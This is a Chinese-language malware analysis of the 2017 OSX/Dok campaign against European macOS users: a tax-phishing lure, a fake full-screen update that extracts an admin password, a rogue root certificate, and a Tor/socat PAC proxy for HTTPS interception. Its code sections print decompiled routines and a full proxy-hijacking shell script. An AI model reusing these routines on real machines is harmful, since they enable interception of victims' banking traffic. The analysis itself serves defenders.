# [事件] OSX Dok伪装欧洲税务文档运行后弹出全屏不可关闭假系统更新遮罩骗取管理员密码植入流氓根证书案

* **攻击类型**：社会工程钓鱼投递 + 全屏伪造系统更新交互锁屏劫持（伪造税务核查附件 / 假冒 `AppStore` 损坏报错与全屏 `"Update All"` 强制提权弹窗 / 恶意根证书与 Tor+Socat PAC 全局中间人代理植入）
* **活跃时间与地区**：2017 年 4 月（初始样本签名于 2017 年 4 月 21 日）— 2017 年 5 月 4 日（变种更新） · 欧洲（主要针对欧洲用户，观测到针对德国用户的德语税务核查钓鱼邮件；应用内置德语与英语双语本土化检测） · 初次发现时在 VirusTotal 检出率为 `0`；为已知首例通过大规模协同邮件钓鱼针对 macOS 用户的恶意软件活动（被分析为 Windows 银行木马 `Retefe` 的 macOS 移植版）
* **涉事软件与样本**：
  * **恶意家族与检测名**：`OSX/Dok`（`OSX.Dok` / `Retefe` macOS 变种；Check Point 检测名：`Trojan.OSX.DOK`、`Trojan.OSX.DOK-Domain`、`Mac OSX/Dok Unauthorized Remote Access`）
  * **伪装载体与签名信息**：钓鱼压缩包 `Dokument.zip`，内含伪装苹果 `Preview`（预览）像素图标的应用程序 `Dokument`（Bundle 名：`Truesteer.AppStore`）；初代样本于 2017 年 4 月 21 日使用有效 Apple 开发者证书 `"Seven Muller"` 签名（后被 Apple 吊销），5 月 4 日新变种更换新 Apple Developer ID（亦被吊销）并增加 `UPX` 加壳混淆
  * **持久化与载荷路径**：复制到 `/Users/Shared/`、Login Item（`AppStore`）、LaunchAgents：`~/Library/LaunchAgents/com.apple.Safari.pac.plist`、`~/Library/LaunchAgents/com.apple.Safari.proxy.plist`（Objective-See 样本中亦观测到 `~/Library/LaunchAgents/com.client.client.plist`）；依赖工具：`Homebrew`（`/usr/local/bin/brew`）、`TOR`、`SOCAT`（`/usr/local/bin/socat`）；临时证书文件：`/tmp/cert.der`
  * **植入根证书与网络基础设施**：向 `/Library/Keychains/System.keychain` 植入并设为受信任根证书（显示名称为 `COMODO RSA Extended Validation Secure Server CA 2`）；Tor 暗网隐藏服务地址：`paoyu7gub72lykuk.onion`（本地监听 `127.0.0.1:5555`，SOCKS 端口 `9050`）；外部 IP 查询接口 `api.ipify.org`
  * **样本 SHA-256 哈希**：
    * 初始报告 IOC：`7819ae7d72fa045baa77e9c8e063a69df439146b27f9c3bb10aef52dcc77c145`、`4131d4737fe8dfe66d407bfd0a0df18a4a77b89347471cc012da8efc93c661a5`
    * 2017 年 5 月 4 日变种 IOC：`3f0130cfd7bf61b8e8226dd4775319c7376a08ec019f9df12875e9ea55992e94`、`cd93142f1e0bac1d73235515bc127f5f9634eafde0bea2d6c294bf3549d612b7`、`4252e482c9801463e6f684c71f70cb64a17ae74957ed8986f2401c653acae1d7`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：税务异常钓鱼邮件投递与伪装文档欺骗

* **行为序列与强迫交互**：
  1. 攻击者向欧洲（含德国）macOS 用户发送协同钓鱼邮件，附件携带名为 `Dokument.zip` 的压缩归档文件。
  2. 用户按邮件指引解压 `Dokument.zip` 后，仅见一个名为 `Dokument` 的文件，其图标被刻意制作成低像素仿冒苹果系统自带 `Preview`（预览）应用的样式，诱使用户误以为是税务核查文档而双击打开。
  3. 由于初代样本带有合法签名的 Apple 开发者证书（`"Seven Muller"`），点击通过 macOS 标准的互联网下载应用程序确认提示框后，即可顺利绕过基础拦截启动执行。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（钓鱼邮件诱饵）】**
> * 针对德国用户的钓鱼邮件以「纳税申报单存在不一致/异常情况（supposed inconsistencies in their tax returns）」为由，诱导收件人解压并查阅附件中的 `Dokument.zip` / `Dokument`。
>
> **【macOS 首次运行系统确认弹窗文案】**
> * `"... is an application downloaded from the Internet. Are you sure you want to open it?"`（`“……是从互联网下载的应用程序。确定要打开吗？”`）

#### 阶段 2：假报错掩护、Login Item 驻留与全屏不可关闭假更新锁屏

* **行为序列与强迫交互**：
  1. `Truesteer.AppStore` 启动后首先将自身复制至 `/Users/Shared/` 目录并从新路径重新执行，同时弹出伪造错误提示框，声称软件包已损坏无法运行，借此打消用户对原文档未正常打开的疑虑。
  2. 随后样本检查系统登录项（Login Items），若存在名为 `"AppStore"` 的旧登录项则先予删除，再通过 `NSAppleScript` 调用 `System Events` 将自身注册为登录项，确保即使受害者重启电脑，恶意程序仍会重新启动直至完成后续载荷安装。
  3. 紧接着，恶意程序在所有桌面窗口最顶层创建全屏置顶遮罩窗口，根据受害者系统语言偏好显示德语或英语提示，阻断用户访问其他任何应用或正常操作电脑（据 Thomas Reed 分析实测，该全屏窗口会顽固停留在屏幕上并在重启后重新出现），迫使用户点击窗口中唯一的 `"Update All"` 按钮。
* **真实诱骗原话 / 界面文案**：

> **【伪造应用损坏弹窗文案】**
> * `"the package is damaged"`（`“软件包已损坏”`）
>
> **【全屏假系统安全更新窗口按钮与原文转述文案】**
> * 按钮文本：`"Update All"`（`“全部更新”`）
>
> **【原文转述话术（全屏更新遮罩提示）】**
> * 遮罩窗口声称操作系统中存在安全问题且已有可用更新，要求用户必须输入管理员密码以继续完成更新（根据系统本地化设置显示德语或英语）。

#### 阶段 3：强制弹出授权框套取管理员密码与免密提权

* **行为序列与强迫交互**：
  1. 受害者因桌面被全屏遮罩锁死无法使用设备，被迫点击 `"Update All"`，恶意程序随即触发系统管理员凭据授权对话框。
  2. 一旦受害者输入管理员密码，恶意程序不仅立刻获得管理员权限，还会向 `/etc/sudoers` 写入配置行赋予当前用户免密 `sudo` 权限，从而避免后续调用 `sudo` 时反复弹出系统密码框引起警觉。
* **真实诱骗原话 / 界面文案**：原文未披露授权弹窗除密码输入框外的额外文字描述。

#### 阶段 4：植入流氓根证书与全局 Tor+PAC 代理实现 HTTPS 中间人劫持

* **行为序列与强迫交互**：
  1. **强关浏览器**：调用 `CloseAllBrowsers` 终止正在运行的 `Safari`、`firefox` 与 `Google Chrome`。
  2. **安装伪造受信任根证书**：将内嵌的 DER 证书字节流写入 `/tmp/cert.der`，执行 `security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain /tmp/cert.der`，向系统钥匙串植入名为 `COMODO RSA Extended Validation Secure Server CA 2` 的恶意根证书。
  3. **部署 Homebrew、Tor 与 Socat 及持久化代理**：利用获取的管理员权限静默安装 `Homebrew`，并通过 `brew` 安装 `tor` 与 `socat`；在 `~/Library/LaunchAgents/` 写入 `com.apple.Safari.pac.plist` 与 `com.apple.Safari.proxy.plist`（部分样本亦见 `com.client.client.plist`），开机自启 `socat` 将本机 `127.0.0.1:5555` 流量经 Tor SOCKS 端口 `9050` 转发至暗网地址 `paoyu7gub72lykuk.onion:80`。
  4. **篡改全局网络代理配置与自删除**：解码并运行内嵌 Base64 脚本，通过 `networksetup` 为本机全部网络接口开启自动代理发现（PAC），将 PAC 地址指向 `http://127.0.0.1:5555/${str}.js?ip=${ip}`。当受害者浏览网页（尤其是网银等金融网站）时，浏览器经 Tor 向攻击者获取代理配置，全部 HTTP/HTTPS 通信均流经攻击者可控代理服务器并受恶意根证书背书，实现对银行凭据的窃听与流量篡改；部署完成后样本将自身删除。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段终端用户侧诱骗话术（均在后台静默完成）。

---

### 真实样本静态逆向与代码对抗特征

* **阶段 1 登录项持久化实现（`-[AppDelegate AddLoginScript]` 反编译代码）**：
```objectivec
void -[AppDelegate AddLoginScript](void * self, void * _cmd) {
    r14 = [NSDictionary new];
    r15 = [[NSString stringWithFormat:
        @"tell application \"System Events\" to make login item at end with properties {path:\"%@\"}",
        self->needLocation] retain];
    rbx = [[NSAppleScript alloc] initWithSource:r15];
    var_28 = r14;
    [rbx executeAndReturnError:&var_28];
    return;
}
```

* **浏览器终止与系统根证书植入（`CloseAllBrowsers` 与 `InstallCert` 反编译代码）**：
```objectivec
void -[AppDelegate CloseAllBrowsers] {
    [@"killall Safari" runAsCommand];
    [@"killall firefox" runAsCommand];
    [@"killall \"Google Chrome\"" runAsCommand];
    return;
}

void -[AppDelegate InstallCert] {
    rbx = [[NSData dataWithBytes:0x100008680 length:*(int32_t *)dword] retain];
    var_38 = rbx;
    r13 = [[@"/tmp/" stringByAppendingPathComponent:@"cert.der"] retain];
    [rbx writeToFile:r13 atomically:0x0];

    r15 = [NSString stringWithFormat:@"security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain %@", r13];
    r12 = [r15 runAsCommand];
    return;
}
```

* **Tor/Socat 隧道与 LaunchAgent 持久化（`InstallTor` 反编译与 `.plist` 载荷）**：
```objectivec
void -[AppDelegate InstallTor](void * self, void * _cmd) {
    // 构造 com.apple.Safari.pac.plist 与 com.apple.Safari.proxy.plist
    // 安装 Homebrew:
    // sudo -u %@ echo |sudo -u %@ /usr/bin/ruby -e "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/master/install)"
    rax = [NSString stringWithFormat:@"SOCKS4A:127.0.0.1:%@:80,socksport=9050", @"paoyu7gub72lykuk.onion"];
    rbx = [[NSArray arrayWithObjects:@"/usr/local/bin/socat", @"tcp4-LISTEN:5555,reuseaddr,fork,keepalive,bind=127.0.0.1", rax, 0x0] retain];
    [r14 setObject:rbx forKeyedSubscript:@"ProgramArguments", rax];
    ...
}
```
```xml
<!-- ~/Library/LaunchAgents/com.client.client.plist (Label: com.apple.Safari.pac) -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC ...>
<plist version="1.0">
<dict>
  <key>KeepAlive</key>
  <true/>
  <key>Label</key>
  <string>com.apple.Safari.pac</string>
  <key>ProgramArguments</key>
  <array>
    <string>/usr/local/bin/socat</string>
    <string>tcp4-LISTEN:5555,reuseaddr,fork,keepalive,bind=127.0.0.1</string>
    <string>SOCKS4A:127.0.0.1:paoyu7gub72lykuk.onion:80,socksport=9050</string>
  </array>
  <key>RunAtLoad</key>
  <true/>
</dict>
</plist>
```

* **全局自动代理篡改脚本（Base64 解码后内容）**：
```bash
#!/bin/sh
ip=$(curl api.ipify.org)
str=$(env LC_CTYPE=C tr -dc "a-zA-Z0-9" < /dev/urandom | head -c 10)
autoProxyURL="http://127.0.0.1:5555/${str}.js?ip=${ip}"

/usr/sbin/networksetup -detectnewhardware
IFS=$'\n'
for i in $(networksetup -listallnetworkservices | tail +2 );
do
  autoProxyURLLocal=`/usr/sbin/networksetup -getautoproxyurl "$i" | head -1 | cut -c 6-`
  echo "$i Proxy set to $autoProxyURLLocal"
  if [[ $autoProxyURLLocal != $autoProxyURL ]]; then
    /usr/sbin/networksetup -setautoproxyurl $i $autoProxyURL
    echo "Set auto proxy for $i to $autoProxyURL"
  fi
  /usr/sbin/networksetup -setautoproxystate "$i" on
  echo "Turned on auto proxy for $i"
done
unset IFS
echo "Auto proxy present, correct & enabled for all interfaces"
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [OSX Malware is Catching Up, and it wants to Read Your HTTPS Traffic - Check Point Research](https://blog.checkpoint.com/research/osx-malware-catching-wants-read-https-traffic)
  * [Mac Malware of 2017 - Objective-See](https://objective-see.org/blog/blog_0x25.html)
